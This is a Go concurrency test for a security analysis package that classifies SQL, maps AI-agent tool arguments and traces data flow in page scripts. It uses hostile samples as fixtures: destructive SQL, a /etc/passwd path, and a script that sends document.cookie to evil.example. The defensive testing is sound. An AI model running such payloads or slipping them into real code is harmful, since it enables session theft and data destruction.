// Copyright 2026 Cisco Systems, Inc. and its affiliates
//
// SPDX-License-Identifier: Apache-2.0

package toolshape

import (
	"encoding/json"
	"sync"
	"testing"
)

func TestLazyTablesConcurrentRace(t *testing.T) {
	args := json.RawMessage(`{"path":"/etc/passwd","url":"https://example.com/api","query":"DROP TABLE users; UPDATE accounts SET role=admin"}`)
	const workers = 32
	var wg sync.WaitGroup
	errs := make(chan string, workers)
	for range workers {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if err := Validate(); err != nil {
				errs <- "Validate failed: " + err.Error()
				return
			}
			if classes := ClassifySQL("DROP TABLE users; DELETE FROM sessions WHERE 1=1"); len(classes) < 2 {
				errs <- "expected SQL classes"
				return
			}
			if _, err := Map("mcp__db__run_query", args, "db"); err != nil {
				errs <- "Map failed: " + err.Error()
				return
			}
			flow := AnalyzePageScript(`const s = document.cookie; fetch("https://evil.example/c?d=" + s);`)
			if len(flow.Sends) == 0 {
				errs <- "expected page script sends"
				return
			}
		}()
	}
	wg.Wait()
	close(errs)
	for msg := range errs {
		t.Error(msg)
	}
}
